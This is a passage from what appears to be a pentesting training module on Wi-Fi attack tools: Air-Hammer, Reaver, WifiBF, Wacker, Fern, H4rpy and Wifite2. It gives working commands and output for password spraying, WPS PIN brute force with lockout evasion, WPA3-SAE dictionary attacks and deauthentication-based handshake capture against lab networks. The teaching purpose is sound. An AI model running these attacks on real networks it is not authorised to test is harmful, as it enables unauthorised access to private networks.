In a password spray attack, we test a single password across multiple users. This is commonly done to identify or reused credentials across an organization. In the following example, we test the password `123456789` against each entry in `usernames.txt`.

```shell
python2 air-hammer.py -i wlan1 -e HTB-Corp -P 123456789 -u usernames.txt 

[0]  Trying mrgrep:123456789...
[1]  Trying felamos:123456789...
[2]  Trying makelaris:123456789...
[3]  Trying mrben:123456789...
[!] VALID CREDENTIALS: mrb3n:123456789
[4]  Trying Sentinal:123456789...
```

Notice that the bruteforce continues even after valid credentials are found. To make Air-Hammer stop after the first successful login, use the `-1` flag.

---

## Resuming an Interrupted Session

If the attack is interrupted or stopped manually, we can resume it from a specific line number using the `-s` flag. This corresponds to the numbered index shown in the output. Here, the attack resumes at line `5`.

```shell
python2 air-hammer.py -i wlan1 -e HTB-Corp -P 123456789 -u usernames.txt -s 5

[5]  Trying cry0l1t3:123456789...
[6]  Trying vautia:123456789...
[7]  Trying 21y4d:123456789...
[8]  Trying Madhukar:123456789...
[9]  Trying bmdyy:123456789...
```

To manage timing and avoid account lockouts, we can use the `-t` flag followed by the delay time. For example, `-t 1` will pause for one second between login attempts.

## Wrapping Up

WPA2-Enterprise is designed to offer better security through individual user authentication, but that security ultimately depends on how well credentials are managed. Bruteforce tools like Air-Hammer demonstrate precisely how weak or reused passwords can expose an otherwise hardened network. 

---


# Reaver

---

[Reaver](https://github.com/t6x/reaver-wps-fork-t6x) is a well-known tool for attacking `Wi-Fi Protected Setup (WPS)`. Specifically, it bruteforces WPS PINs in order to recover the underlying WPA/WPA2 passphrase. 

WPS was introduced to simplify Wi-Fi connections, allowing users to authenticate via a physical button press or an 8-digit PIN. However, the protocol's [design flaw](https://www.kb.cert.org/vuls/id/723755) drastically reduces the number of guesses required to crack it. Combined with other weaknesses like null PIN acceptance, poor random number generation, and lack of rate limiting, WPS became a ripe target in wireless security assessments. 

#### Installing Reaver

To get started with Reaver, we need to install a few dependencies. 

```shell
sudo apt -y install build-essential libpcap-dev aircrack-ng pixiewps
```

Next, clone the official Reaver WPS fork from GitHub and compile it from source.

```shell
git clone https://github.com/t6x/reaver-wps-fork-t6x
cd reaver-wps-fork-t6x/src
./configure
make
```

Once the build completes, the compiled binaries will beavailable inside the `reaver-wps-fork-t6x/src` directory. 


```shell
reaver -h

Required Arguments:
	-i, --interface=<wlan>          Name of the monitor-mode interface to use
	-b, --bssid=<mac>               BSSID of the target AP

Optional Arguments:
	-m, --mac=<mac>                 MAC of the host system
	-e, --essid=<ssid>              ESSID of the target AP
	-c, --channel=<channel>         Set the 802.11 channel for the interface (implies -f)
	-s, --session=<file>            Restore a previous session file
	-C, --exec=<command>            Execute the supplied command upon successful pin recovery
	-f, --fixed                     Disable channel hopping
	-5, --5ghz                      Use 5GHz 802.11 channels
	-v, --verbose                   Display non-critical warnings (-vv or -vvv for more)
	-q, --quiet                     Only display critical messages
	-h, --help                      Show help

Advanced Options:
	-p, --pin=<wps pin>             Use the specified pin (may be arbitrary string or 4/8 digit WPS pin)
	-d, --delay=<seconds>           Set the delay between pin attempts [1]
	-l, --lock-delay=<seconds>      Set the time to wait if the AP locks WPS pin attempts [60]
	-g, --max-attempts=<num>        Quit after num pin attempts
	-x, --fail-wait=<seconds>       Set the time to sleep after 10 unexpected failures [0]
	-r, --recurring-delay=<x:y>     Sleep for y seconds every x pin attempts
	-t, --timeout=<seconds>         Set the receive timeout period [10]
	-T, --m57-timeout=<seconds>     Set the M5/M7 timeout period [0.40]
	-A, --no-associate              Do not associate with the AP (association must be done by another application)
	-N, --no-nacks                  Do not send NACK messages when out of order packets are received
	-S, --dh-small                  Use small DH keys to improve crack speed
	-L, --ignore-locks              Ignore locked state reported by the target AP
	-E, --eap-terminate             Terminate each WPS session with an EAP FAIL packet
	-J, --timeout-is-nack           Treat timeout as NACK (DIR-300/320)
	-F, --ignore-fcs                Ignore frame checksum errors
	-w, --win7                      Mimic a Windows 7 registrar [False]
	-K, --pixie-dust                Run pixiedust attack
	-Z                              Run pixiedust attack
	-O, --output-file=<filename>    Write packets of interest into pcap file
```


---

## WPS PIN Brute-Force

Prior to using Reaver, we must first ensure that our wireless interface is set monitor mode. For this particular step, we will use the `iw` utility.

```shell
sudo iw dev wlan0 interface add mon0 type monitor
sudo ifconfig mon0 up
```

<div class="alert alert-primary fade show" role="alert">
  <i class="mdi mdi-information-outline mr-2"></i> <b>Note:</b> Enabling monitor mode with airmon-ng may cause reaver to malfunction.
</div>
<br>

We're also going to need the BSSID of the target WPS access point. To scan for WPS access points, we can use `airodump-ng` while supplying the `--wps` amd `--ignore-negative-one` flags.

```shell
sudo airodump-ng mon0 --wps --ignore-negative-one

 CH  8 ][ Elapsed: 0 s ][ 2024-06-26 10:06 

 BSSID              PWR  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH WPS    ESSID

 AE:EB:B0:11:A0:1E  -28       11        0    0   1   54   WPA2 CCMP   PSK  2.0    HackMe   
 B2:A5:1D:E1:B2:11  -28       11        0    0   1   54   WPA2 CCMP   PSK  2.0    HackTheBox
 5A:1A:59:B7:E7:97  -28       11        0    0   1   54   WPA2 CCMP   PSK  2.0    HackMe2      

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes
```


Once we've identified the target AP, we can proceed to execute reaver, which will bruteforce every possible PIN (`11,000` in total). We will also specify the channel using the `-c` flag, just in case our interface isn't configured for the right frequency.


```shell
sudo reaver -i mon0 -b AE:EB:B0:11:A0:1E -c 1 

Reaver v1.6.5 WiFi Protected Setup Attack Tool
Copyright (c) 2011, Tactical Network Solutions, Craig Heffner <cheffner@tacnetsol.com>

[+] Waiting for beacon from AE:EB:B0:11:A0:1E
[+] Received beacon from AE:EB:B0:11:A0:1E
[!] Found packet with bad FCS, skipping...
[+] Associated with AE:EB:B0:11:A0:1E (ESSID: HackMe)
[+] Associated with AE:EB:B0:11:A0:1E (ESSID: HackMe)
[+] Associated with AE:EB:B0:11:A0:1E (ESSID: HackMe)
[+] WPS PIN: '01235678'
[+] WPA PSK: '<SNIP>'
[+] AP SSID: 'HackMe'
```

When the correct PIN is found, reaver prints it to the console along with the plaintext WPA PSK.

#### Partial WPS PIN Brute-Force

Suppose we have knowledge of the first four digits of the WPS PIN. In this scenario, we can use the `-p` option followed by the four known digits, and reaver will bruteforce the rest.


```shell
sudo reaver -i mon0 -b B2:A5:1D:E1:B2:11 -c 1 -p 1234

Reaver v1.6.5 WiFi Protected Setup Attack Tool
Copyright (c) 2011, Tactical Network Solutions, Craig Heffner <cheffner@tacnetsol.com>

[+] Waiting for beacon from B2:A5:1D:E1:B2:11
[+] Received beacon from B2:A5:1D:E1:B2:11
[!] Found packet with bad FCS, skipping...
[+] Associated with B2:A5:1D:E1:B2:11 (ESSID: GammerZone)
[+] Associated with B2:A5:1D:E1:B2:11 (ESSID: GammerZone)
[+] Associated with B2:A5:1D:E1:B2:11 (ESSID: GammerZone)
[+] Associated with B2:A5:1D:E1:B2:11 (ESSID: GammerZone)
[+] Associated with B2:A5:1D:E1:B2:11 (ESSID: GammerZone)
[+] Associated with B2:A5:1D:E1:B2:11 (ESSID: GammerZone)
[+] 90.91% complete @ 2024-06-21 11:32:33 (0 seconds/pin)
[+] Associated with B2:A5:1D:E1:B2:11 (ESSID: GammerZone)
[+] Associated with B2:A5:1D:E1:B2:11 (ESSID: GammerZone)
[+] Associated with B2:A5:1D:E1:B2:11 (ESSID: GammerZone)
[+] Associated with B2:A5:1D:E1:B2:11 (ESSID: GammerZone)
[+] Associated with B2:A5:1D:E1:B2:11 (ESSID: GammerZone)
[+] 91.48% complete @ 2024-06-21 11:34:23 (1 seconds/pin)
[+] Associated with B2:A5:1D:E1:B2:11 (ESSID: GammerZone)
[+] Associated with B2:A5:1D:E1:B2:11 (ESSID: GammerZone)
[+] Associated with B2:A5:1D:E1:B2:11 (ESSID: GammerZone)
[+] Associated with B2:A5:1D:E1:B2:11 (ESSID: GammerZone)
[+] WPS PIN: '12345678'
[+] WPA PSK: '<SNIP>'
[+] AP SSID: 'GammerZone'
```

#### Null PIN 

Some WPS enabled access points will actually accept an empty or "Null" PIN. To attempt this, we can use the `-p ""` or `-p " "` command-line flag.

```shell
reaver -b 5A:1A:59:B7:E7:97 -c 1 -i mon0 -p " "

Reaver v1.6.5 WiFi Protected Setup Attack Tool
Copyright (c) 2011, Tactical Network Solutions, Craig Heffner <cheffner@tacnetsol.com>

[+] Waiting for beacon from 5A:1A:59:B7:E7:97
[+] Received beacon from 5A:1A:59:B7:E7:97
[!] Found packet with bad FCS, skipping...
[+] Associated with 5A:1A:59:B7:E7:97 (ESSID: Teddy)
[+] WPS PIN: ' '
[+] WPA PSK: '<SNIP>'
[+] AP SSID: 'Teddy'
```

#### Retrieving WPA-PSK from Known PIN

Let's say we know the WPS PIN but not the pre-shared key. We can pass the PIN directly to Reaver to retrieve the plaintext WPA-PSK. 

```shell
sudo reaver -i mon0 -b 60:38:E0:2A:4F:21 -p 88766197

<snip>
[+] Pin Cracked in 5 seconds
[+] WPS PIN: '88766197'
[+] WPS PSK: 'WPS-Attacks'
[+] AP SSID: 'HTB-Wireless'
```

Even if we don't already know the correct PIN, this functionality is still useful. Scripts such as [WPS-PIN](https://github.com/linkp2p/WPS-PIN) implement known manufacturer algorithms and checksum patterns to generate a list of likely WPS PINs, which can then be tested with Reaver.

---

## Attacking Secured WPS Access Points

Most modern routers implement WPS lockout mechanisms after a small number of failed PIN attempts, typically between 3 and 10, enforcing temporary lockouts such as 5 minutes to deter brute-force attacks. Fortunately, Reaver includes several options that allow us to fine-tune the attack and reduce the chance of triggering these protections.


| Option | Purpose | Effect on Lockouts |
|--------|---------|--------------------|
| `-d, --delay=<seconds>` | Adds a delay between each PIN attempt | Slows the brute-force rate to reduce the risk of triggering a lockout |
| `-r, --recurring-delay=<x:y>` | After every X PIN attempts, pause for Y seconds | Mimics normal traffic patterns to avoid detection and delay lockout |
| `-l, --lock-delay=<seconds>` | Waits this long before resuming if the access point reports a locked state | Prevents Reaver from retrying too soon and re-triggering the lockout |
| `-x, --fail-wait=<seconds>` | Adds a delay after communication failures or session errors | Helps avoid repeated failures that could lead to a lockout |
| `-L, --ignore-locks` | Ignores the access point's lockout flag and continues attempting | Useful for testing unreliable lockout indicators, but can trigger real lockouts if misused. Use with caution |

With the right configuration, we can:
- `Throttle` the speed of PIN attempts to avoid hitting lockout thresholds
- `Pause` and `resume` intelligently after lockouts are detected
- `Ignore` false positives from access points that misreport their lockout state

---

## Moving On

Reaver has long been a staple tool for WPS attacks. While modern routers often disable WPS by default or include stronger protections, understanding how to assess and exploit WPS remains an essential pentesting skill. To explore the topic further, check out the [Attacking Wi-Fi Protected Setup (WPS)](https://academy.hackthebox.com/module/details/186) module.

---


# WifiBF

The next tool we will be discussing is elegant in its simplicity. A lightweight Python script with minimal dependencies, [WifiBF](https://github.com/Squuv/WifiBF) can be run from Windows, Linux, or macOS attack hosts with ease. It performs basic dictionary attacks against WPA and WPA2 Wi-Fi networks by attempting to connect using each password in a provided wordlist. While it lacks the advanced capabilities of more complex frameworks, WifiBF is easy to set up and use, making it a practical choice for quick tests or situations where minimal configuration is required.

## Setting Up WifiBF

To begin, we must install the `pywifi` library, which provides Python bindings for managing wireless interfaces.

```shell
wget https://files.pythonhosted.org/packages/b4/83/af4c284db4a9c87af92525f1d755426e9dc04aef80be8c54b0ae6628105d/pywifi-1.1.12.tar.gz
tar -xvzf pywifi-1.1.12.tar.gz
cd pywifi-1.1.12
sudo pip3 install .
```

Once `pywifi` is installed, we can clone the WifiBF repository and launch the tool. It is fully standalone and does not require compilation or external configuration.

```shell
git clone https://github.com/Squuv/WifiBF.git && cd WifiBF
sudo python3 WifiBF.py -h
 
usage: WifiBF.py [-h] [-s] [-w] [-v ]

argparse Example

options:
  -h, --help        show this help message and exit
  -s , --ssid       SSID = WIFI Name..
  -w , --wordlist   keywords list ...
  -v , --version    version
```

---

## Bruteforcing with WifiBF

Before starting the brute-force attack with `WifiBF`, we need to enable monitor mode on the interface. We can do this using `airmon-ng`.

```shell
sudo airmon-ng start wlan0

Found 4 processes that could cause trouble.
Kill them using 'airmon-ng check kill' before putting
the card in monitor mode, they will interfere by changing channels
and sometimes putting the interface back in managed mode

    PID Name
    178 avahi-daemon
    192 wpa_supplicant
    197 avahi-daemon
    206 NetworkManager

PHY	Interface	Driver		Chipset

phy1	wlan0		mac80211_hwsim	HTB Chipset of 802.11 radio(s) for mac80211
		(mac80211 monitor mode vif enabled for [phy1]wlan0 on [phy1]wlan0mon)
		(mac80211 station mode vif disabled for [phy1]wlan0)
```

Now, to begin a bruteforce attempt, supply the `SSID` of the target access point and the path of the chosen `wordlist`.

```shell
sudo python3 WifiBF.py -s HackTheBox-PSK -w words.txt 
 
 [+] You are using   Linux x86_64 ...
```

As the attack proceeds, WifiBF clears the screen and prints each attempted password in real time. Failed attempts are listed until a correct password is found, at which point success is immediately reported.

```shell
 [~] Cracking...
 [1] Crack Failed using password
 [2] Crack Failed using aerospace
 [3] Crack Failed using accurate
 [4] Crack Failed using 17171717
 [5] Crack Failed using 159159159
 [6] Crack Failed using 123456as
 [7] Crack Failed using 00112233
 [8] Crack Failed using 00001111
 [9] Crack Failed using Azerty123
 [10] Crack Failed using Azure123
 [11] Crack Failed using origin123
 [12] Crack Failed using Holla123
 [13] Crack Failed using 20192019
 [14] Crack Failed using 123456789
 [15] Crack Failed using 12345678
  [*] Crack Success!
  [*] Password is hello123
```

Due to how the original script is written, WifiBF can sometimes fail to detect a correct password if the wireless interface is not in monitor mode. This limitation stems from timing issues and how authentication status is handled within the script. To avoid this issue and allow the tool to work properly in managed mode, use this [improved version of WifiBF](https://raw.githubusercontent.com/jarednexgent/WifiBF/refs/heads/master/WifiBF.py), which includes updated logic for more reliable password verification.

<div class="alert alert-primary fade show" role="alert">
	<i class="mdi mdi-information-outline mr-2"></i> Note: Please wait for 5-10 minutes after the target spawns before performing the attack.
</div>
<br>

---

## Wrapping Up

While WifiBF is simple by design, it can be quite effective in scenarios where handshake capture isn't feasible, or where rapid verification of known or suspected PSKs is required. 

---


# Wacker

---

[Wacker](https://github.com/blunderbuss-wctf/wacker) is a Python-based tool that performs online, wordlist-driven bruteforce attacks against WPA3-SAE networks. It leverages the [`wpa_supplicant`](https://linux.die.net/man/8/wpa_supplicant) control interface to manage authentication attempts and monitor connection status and real-time event notifications.

![Attacker sends "Is this the correct password?" to WPA3-SAE AP; AP replies "No, here’s a deauthentication."](images/module-298-032.png)

Unlike WPA2-PSK, which uses a four-way handshake vulnerable to offline password cracking, WPA3 introduced [Simultaneous Authentication of Equals (SAE)](https://en.wikipedia.org/wiki/Simultaneous_Authentication_of_Equals), also referred to as the `Dragonfly handshake`. SAE is resistant to offline attacks because each password attempt must be processed via live interaction with the access point. This transforms the attack strategy from passive capture-and-crack to active, online credential testing, which is the core method that Wacker implements.

---

## Preparing the Environment

Wacker requires a patched and rebuilt version of `wpa_supplicant` to expose low-level hooks needed for controlling and monitoring SAE authentication attempts.

```shell
apt-get install -y pkg-config libnl-3-dev gcc libssl-dev libnl-genl-3-dev
cp defconfig wpa_supplicant-2.10/wpa_supplicant/.config
git apply wpa_supplicant.patch
cd wpa_supplicant-2.10/wpa_supplicant
make -j4
```

Once that’s done, we can run `wacker.py` to view available options.

```shell
python3 wacker.py --help

usage: wacker.py [-h] --wordlist WORDLIST --interface INTERFACE --bssid BSSID
                 --ssid SSID --freq FREQ [--start START_WORD] [--debug]

A WPA3 dictionary cracker. Must run as root!

optional arguments:
  -h, --help            show this help message and exit
  --wordlist WORDLIST   wordlist to use
  --interface INTERFACE interface to use
  --bssid BSSID         bssid of the target
  --ssid SSID           the ssid of the WPA3 AP
  --freq FREQ           frequency of the ap
  --start START_WORD    word to start with in the wordlist
  --debug               increase logging output
```

To launch a bruteforce attempt, we'll need to specify:
- `A wordlist file containing candidate passwords`  
- `A network interface in managed mode`  
- `The BSSID of the target access point`  
- `The SSID of the target network`  
- `The access point's operating frequency (in MHz)`

---

## WPA3 Bruteforcing

Consider the following scan results from a wireless recon session.

```shell
sudo airodump-ng wlan0mon

 BSSID              PWR  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID
 9C:9A:03:39:BD:7B  -28       18        0    0   1   54   WPA3 CCMP   SAE  HackTheBox-Secure
 52:CD:8C:79:AD:14  -28       18        0    0   1   54   WPA  TKIP   MGT  HackTheBox-Corp
 52:CD:8C:79:AD:87  -47       18        0    0   1   54   WPA2 CCMP   PSK  HackMe
```

From this scan, we identify `HackTheBox-Secure` as a WPA3 network operating on `channel 1`.
 
Since Wacker requires a frequency rather than a channel number, we consult [this reference](https://www.everythingrf.com/community/2-4-ghz-wi-fi-802-11b-g-n-channels-and-frequency-band) to convert `channel 1` to its corresponding frequency: `2412 MHz`. We'll use that value in our command when launching the bruteforce attack.

```shell
python3 wacker.py --interface wlan1 --wordlist rockyou.txt --ssid HackTheBox-Secure --freq 2412 --bssid 9C:9A:03:39:BD:7B

Starting wpa_supplicant...
Successfully initialized wpa_supplicant
rfkill: Cannot open RFKILL control device
Start time: 28 Aug 2025 03:35:27
     294 / 14344391 words (0.00%) :   56 words/sec : 0.002 hours lapsed :    71.40 hours to exhaust (31 Aug 2025 02:59:27)
     Found the password: 'cuteako'
     
Stop time: 28 Aug 2025 03:35:34
```

Once the password is discovered, Wacker prints it to the console.

Additionally, Wacker creates several [files](https://github.com/blunderbuss-wctf/wacker/blob/master/README.md#Files-of-interest) of interest that can be found under `/tmp/wacker`. 

```shell
ls /tmp/wacker

wlan1  wlan1_client  wlan1.conf  wlan1.pid  wlan1_wacker.log
```

These files contain additional data such as debug logs and messages from `wpa_supplicant`.

---

## Running Multiple Wacker Instances

Wacker also supports parallel attacks across multiple wireless NICs. 

![Attacker tries multiple passwords on WPA3-SAE AP using several clients; only password5 is correct and accepted.](images/module-298-033.png)

We can use `iwconfig` to view the available Wi-Fi interfaces our attack host.

```shell
iwconfig

wlan0     IEEE 802.11  ESSID:off/any  
          Mode:Managed  Access Point: Not-Associated   Tx-Power=20 dBm   
          Retry short limit:7   RTS thr:off   Fragment thr:off
          Encryption key:off
          Power Management:on

wlan1     IEEE 802.11  Mode:Master  Tx-Power=20 dBm   
          Retry short limit:7   RTS thr:off   Fragment thr:off
          Power Management:on

wlan2     IEEE 802.11  Mode:Monitor  Frequency:2.412 GHz  Tx-Power=20 dBm   
          Retry short limit:7   RTS thr:off   Fragment thr:off
          Power Management:on

wlan3     IEEE 802.11  ESSID:off/any  
          Mode:Managed  Access Point: Not-Associated   Tx-Power=20 dBm   
          Retry short limit:7   RTS thr:off   Fragment thr:off
          Encryption key:off
          Power Management:on
```


From this output, we can confirm that four interfaces are present. Wacker includes a script to divide a wordlist into chunks, allowing each interface to process a different section. This eliminates overlap and improves overall speed. 

For instance, we can run the following command to split `rockyou.txt` into four segments:

```shell
./split.sh 4 rockyou.txt 

  1434440 rockyou.txt.aaa
  1434440 rockyou.txt.aab
  1434431 rockyou.txt.aac
  1434431 rockyou.txt.aad
 14344391 total

```

Each of these files can now be assigned to a different wireless NIC.

```shell
python3 wacker.py --interface wlan0 --wordlist rockyou.txt.aaa --ssid HackTheBox-Secure --freq 2412 --bssid 9C:9A:03:39:BD:7B
python3 wacker.py --interface wlan1 --wordlist rockyou.txt.aab --ssid HackTheBox-Secure --freq 2412 --bssid 9C:9A:03:39:BD:7B
python3 wacker.py --interface wlan2 --wordlist rockyou.txt.aac --ssid HackTheBox-Secure --freq 2412 --bssid 9C:9A:03:39:BD:7B
python3 wacker.py --interface wlan3 --wordlist rockyou.txt.aad --ssid HackTheBox-Secure --freq 2412 --bssid 9C:9A:03:39:BD:7B
```

By spreading the load across multiple interfaces, we speed up the cracking process and reduce redundancy.

---

## Moving On

With Wacker in our toolkit, we've now explored bruteforce methods targeting WPA2-PSK, WPA2-Enterprise, WPS, and WPA3-SAE. Next, we'll dive into frameworks that automate complex, multi-stage wireless attacks.

---


# Fern Wi-Fi Cracker

---

[Fern WiFi Cracker](https://github.com/savio-code/fern-wifi-cracker) is an open-source wireless auditing tool that provides a graphical user interface (GUI) for performing common Wi-Fi attacks. Built in Python with a PyQT interface, Fern wraps tools from the `aircrack-ng` suite and integrates others like `reaver`, `xterm`, and `macchanger` to simplify complex wireless attacks and streamline testing workflows. Although it's less flexible than its command-line counterparts, Fern excels in quick assessments and demonstrations where visual feedback and automation are valuable.

There are several core features that Fern offers, covering both offensive and diagnostic use cases:

| **Feature** | **Description** |
| ---- | ---- |
| `WEP/WPA/WPA2 Cracking` | Automates the process of capturing handshakes and dictionary-based cracking |
| `WPS Attacks` | Can use tools like Reaver for brute-forcing WPS pins |
| `Session Hijacking` | Captures traffic and session cookies using mitmproxy or sslstrip style attacks |
| `Man-in-the-Middle (MitM) Attacks` | Supports traffic injection, DNS spoofing, and potentially SSL stripping |

Now that we know what Fern brings to the table, let's discuss the tool's installation and usage.

---

## Fern Installation

We will first clone the repository.

```shell
git clone https://github.com/savio-code/fern-wifi-cracker.git
```

Next, we need to install the various software dependencies.

```shell
sudo apt update && sudo apt install -y python3 python3-pyqt5 macchanger xterm aircrack-ng subversion python3-scapy libxcb-xinerama0
```

Finally, we can run `execute.py` to launch the tool.

```shell
sudo -E python3 execute.py 
```

Let's walk through a sample WPA/WPA2 attack using Fern.

---

## WPA2-PSK Handshake Capture

When using Fern WIFI Cracker, we can expect the following workflow.

1. `Enable Monitor Mode`: Fern will call airmon-ng (or use its own wrapper).
2. `Scan for Networks`: Passive scan with airodump-ng backend.
3. `Select Target`: Choose a WEP/WPA network.
4. `Deauthentication Attack`: Send deauth packets to kick a client and capture WPA handshake.
5. `Handshake Capture + Crack`: Run aircrack-ng with a dictionary or wordlist to brute-force the PSK.

We start by selecting an interface from the `Select Interface` drop-down menu. Here, we choose `wlan0`.

![Fern WiFi Cracker main screen with large green Wi-Fi icon, interface selection set to wlan0, scan, key database, and toolbox buttons, and status messages.](images/module-298-041.png)

Next, we will scan for access points.

![Fern WiFi Cracker main screen: wlan0 selected, monitor mode enabled, scan active, 16 WPA networks detected, no WEP networks, key database empty.](images/module-298-040.png)

As scanning continues, more access points may be discovered. In this example, 64 access points were found.

![Fern WiFi Cracker main screen with wlan0 selected, monitor mode enabled, scan active, 64 WPA networks detected, no WEP networks, and key database empty.](images/module-298-039.png)

By clicking the button labeled `WiFi WPA`, it brings us to the attack panel.

![Attack panel with four Wi-Fi targets (HackMe, HackMe2, HackTheBox, HackTheBox-PSK), HackMe selected, showing WPA encryption and options for regular or WPS attack.](images/module-298-038.png)

Here, we select the `HackMe2` access point as our target and click the `Attack` button to begin probing for associated clients.

![Attack panel with HackMe2 Wi-Fi selected, showing WPA encryption, WPS support, and options for regular or WPS attack.](images/module-298-037.png)

Once the MAC address of the client(s) has been discovered, Fern will proceed to deauthenticate them. 

![Attack panel with HackMe2 Wi-Fi selected, WPA encryption, handshake status in progress, and dictionary file loaded.](images/module-298-036.png)

When the client reconnects, Fern will capture WPA handshake. We can then click `browse` button to select our desired wordlist and begin the brute-forcing process.

![File selection dialog showing "wordlist.txt" highlighted in the Fern-Wifi-Cracker directory.](images/module-298-035.png)

Upon a successful password crack, the plaintext PSK will be displayed on screen.

![Attack panel with HackMe2 Wi-Fi selected, WPA handshake captured, wordlist used, and WPA key found and displayed.](images/module-298-034.png)

---


# H4rpy

[H4rpy](https://github.com/MS-WEB-BN/h4rpy) is an automated WPA/WPA2-PSK attack tool that acts as a wrapper around the `aircrack-ng` suite. It uses the [Terminator](https://gnome-terminator.org/) terminal emulator to present a streamlined, multi-pane interface that runs several attack stages in parallel. This design allows us to manage scanning, handshake capture, and password cracking from a single screen.

#### Installation

To get started with H4rpy, clone the repository and run the setup script included in the project.

```shell
git clone https://github.com/MS-WEB-BN/h4rpy/
cd h4rpy
sudo bash config.sh
sudo chmod +x h4rpy
```

Once installed, you can launch the tool by running:

```shell
sudo ./h4rpy
```

Now, let us walk through a typical WPA2-PSK attack scenario.

---

## WPA2-PSK Attack Workflow

H4rpy streamlines the classic WPA2-PSK cracking process by automating the following steps:
1. `Enabling monitor mode on the wireless interface` 
2. `Scanning for nearby access points`  
3. `Sending deauthentication packets to clients to force handshake replays` 
4. `Capturing WPA/WPA2 4-way handshakes` 
5. `Running a dictionary-based attack against the captured handshake` 

The interface is split into four panes:

- `Top-left`: Enables monitor mode and scans for access points by capturing raw 802.11 frames
- `Top-right`:  Captures packets from the selected AP and listens for handshakes
- `Bottom-left`: Sends deauthentication packets to clients connected to the AP  
- `Bottom-right`: Launches a dictionary-based password attack on the captured handshake

![Four terminal windows running a Wi-Fi attack tool: prompts for network interface, MAC address, deauthentication attack, and wordlist selection.](images/module-298-048.png)


---

## Launching the Attack

Begin by typing your wireless interface name (e.g., `wlan0`) into the top-left pane and press `Enter`. This will place the interface in monitor mode and initiate a scan of nearby access points.

![Four terminal windows: top left lists detected Wi-Fi networks and details, top right prompts for MAC address, bottom left prompts to start deauthentication attack, bottom right prompts for wordlist selection.](images/module-298-047.png)

Once you've identified the target access point, stop the scan with `[Ctrl+C]`. 

Then, copy the BSSID of the target AP and paste it into the top-right pane. Press `Enter`, then input the AP's channel (e.g., `1`) and choose an output directory name (e.g., `hackthebox`) for saving the capture.

![Four terminal windows: top left lists Wi-Fi networks, top right shows selected BSSID 52:CD:8C:79:AD:89, channel 1, and output directory "hackthebox", bottom left prompts to start deauthentication, bottom right prompts for wordlist selection.](images/module-298-046.png)

This will trigger a focused scan on the selected access point.

![Four terminal windows: top left displays Wi-Fi networks and handshake capture; top right shows selected network HackTheBox and handshake status; bottom left prompts to start deauthentication attack; bottom right lists available wordlists for brute-forcing.](images/module-298-045.png)

Once a client device is connected to the AP, switch to the bottom-left pane and press `Enter`.

Provide the client's MAC address and specify the number of deauthentication packets to send (for example, `30`).

![Four terminal windows: top shows Wi-Fi network and handshake info, bottom left sends 30 deauthentication packets to client 52:CD:8C:79:AD:87, bottom right prompts for wordlist selection.](images/module-298-044.png)

After pressing `Enter`, H4rpy will begin sending deauthentication frames. 

When the client reconnects, the handshake should be captured automatically.

![Four terminal windows: top left shows WPA handshake capture for 52:CD:8C:79:AD:89, top right displays HackTheBox network info, bottom left logs repeated deauthentication packets sent to 52:CD:8C:79:AD:87, bottom right prompts for brute-force wordlist selection.](images/module-298-043.png)

Finally, in the bottom-right pane, choose a wordlist to begin the dictionary attack. For example, selecting option `3` will use one of the pre-configured lists included with the tool.

![Four terminal windows: top left and top right show Wi-Fi network and handshake info, bottom left logs deauthentication packets, bottom right confirms WPA key found with passphrase "nwo4life".](images/module-298-042.png)

If successful, the passphrase will be displayed on-screen in the bottom-right pane.

---


# Wifite2

---

[Wifite2](https://github.com/derv82/wifite2) is a complete rewrite of the original [Wifite](https://github.com/derv82/wifite) tool and is designed to automate the process of auditing wireless networks. Similar to Fern WiFi Cracker, it serves as a wrapper around tools like `aircrack-ng`, streamlining common Wi-Fi attacks into a guided, user-friendly workflow.

It supports multiple attack vectors against WEP, WPA, and WPS networks, making it a versatile all-in-one option for wireless penetration testing.

#### Key Features

| **Feature** | **Description** |
| ----- | ----- |
| `WPA/WPA2 attacks` | 4-way handshake capture, PMKID hash capture, and offline dictionary/brute-force cracking. |
| `WPS attacks` | Offline Pixie-Dust attack, brute-force PIN attack. |
| `WEP attacks` | Includes chop-chop, fragmentation, replay, caffe-latte, hirte, and others. |
| `Automation` | Automatically enables monitor mode, scans targets, captures handshakes, and runs chosen attacks. |
| `Validation` | Verifies handshakes using multiple tools. |

---

## Installing Wifite2

We can clone the repository and launch it using `Wifite.py`.

```shell
git clone https://github.com/derv82/wifite2.git
cd wifite2
sudo python3 Wifite.py
```

Another option is to install it system-wide. This will let us invoke the command `wifite` from any terminal.

```shell
sudo python3 setup.py install
```

Once installed, we can view Wifite2's help menu using the `-h` argument to see all the commands it supports.

```shell
python3 Wifite.py -h
   .               .    
 .´  ·  .     .  ·  `.  wifite 2.2.5
 :  :  :  (¯)  :  :  :  automated wireless auditor
 `.  ·  ` /¯\ ´  ·  .´  https://github.com/derv82/wifite2
   `     /¯¯¯\     ´    

options:
  -h, --help             show this help message and exit

SETTINGS:
  -v, --verbose          Shows more options (-h -v). Prints commands and outputs. (default: quiet)
  -i [interface]         Wireless interface to use, e.g. wlan0mon (default: ask)
  -c [channel]           Wireless channel to scan (default: all 2Ghz channels)
  -mac, --random-mac     Randomize wireless card MAC address (default: off)
  -p [scan_time]         Pillage: Attack all targets after scan_time (seconds)
  --kill                 Kill processes that conflict with Airmon/Airodump (default: off)
  --clients-only         Only show targets that have associated clients (default: off)
  --nodeauths            Passive mode: Never deauthenticates clients (default: deauth targets)

WEP:
  --wep                  Show only WEP-encrypted networks
  --require-fakeauth     Fails attacks if fake-auth fails (default: off)
  --keep-ivs             Retain .IVS files and reuse when cracking (default: off)

WPA:
  --wpa                  Show only WPA-encrypted networks (includes WPS)
  --new-hs               Captures new handshakes, ignores existing handshakes in hs (default: off)
  --dict [file]          File containing passwords for cracking (default: ./wordlist-top4800-probable.txt)

WPS:
  --wps                  Show only WPS-enabled networks
  --wps-only             Only use WPS PIN & Pixie-Dust attacks (default: off)
  --bully                Use bully program for WPS PIN & Pixie-Dust attacks (default: reaver)
  --ignore-locks         Do not stop WPS PIN attack if AP becomes locked (default: stop)

PMKID:
  --pmkid                Only use PMKID capture, avoids other WPS & WPA attacks (default: off)
  --pmkid-timeout [sec]  Time to wait for PMKID capture (default: 30 seconds)

COMMANDS:
  --cracked              Print previously-cracked access points
  --check [file]         Check a .cap file (or all hs/*.cap files) for WPA handshakes
  --crack                Show commands to crack a captured handshake
```

As shown, Wifite2 allows us to specify different attack modes. Some of the important ones include:

| **Option** | **Description** |
| --- | --- |
